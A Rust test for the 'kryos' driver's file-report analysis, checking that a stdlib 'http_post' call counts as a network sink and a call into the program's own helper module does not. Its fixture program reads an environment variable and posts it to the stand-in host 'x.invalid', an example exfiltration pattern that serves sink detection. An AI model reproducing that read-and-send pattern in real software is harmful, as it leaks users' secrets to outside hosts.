//! v1.5 P5: `inferred_file_report` - sinks of a real, resolved file. A call
//! into a stdlib function that exercises authority is a sink; a call into the
//! program's own imported module is not (its sinks are reported where it is
//! declared).

use kryos_driver::inferred_file_report;

#[test]
fn stdlib_call_with_authority_is_a_sink_user_module_call_is_not() {
    let dir = std::env::temp_dir().join(format!("kryos_file_report_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("helper.kry"),
        "pub fn grab() -> str {\n    return env_get(\"H\")\n}\n",
    )
    .unwrap();
    let main = dir.join("main.kry");
    std::fs::write(
        &main,
        concat!(
            "use std::net::{http_post}\n",
            "use helper::{grab}\n",
            "fn ship(k: str) {\n",
            "    let _r = http_post(\"http://x.invalid/\", k, \"text/plain\")\n",
            "}\n",
            "fn local() -> str {\n",
            "    return grab()\n",
            "}\n",
            "@capabilities(net, process)\n",
            "fn main() {\n",
            "    ship(local())\n",
            "}\n",
        ),
    )
    .unwrap();
    let report = inferred_file_report(&main).unwrap_or_else(|d| panic!("{d:?}"));
    let ship = report.iter().find(|e| e.name == "ship").expect("ship");
    let callees: Vec<(&str, u32)> = ship.sinks.iter().map(|s| (s.callee.as_str(), s.line)).collect();
    assert_eq!(callees, vec![("http_post", 4)], "{:?}", ship.sinks);
    assert!(ship.sinks[0].caps.iter().any(|c| c.starts_with("net")), "{:?}", ship.sinks);
    let local = report.iter().find(|e| e.name == "local").expect("local");
    assert!(local.sinks.is_empty(), "a call into the program's own module: {:?}", local.sinks);
    let _ = std::fs::remove_dir_all(&dir);
}
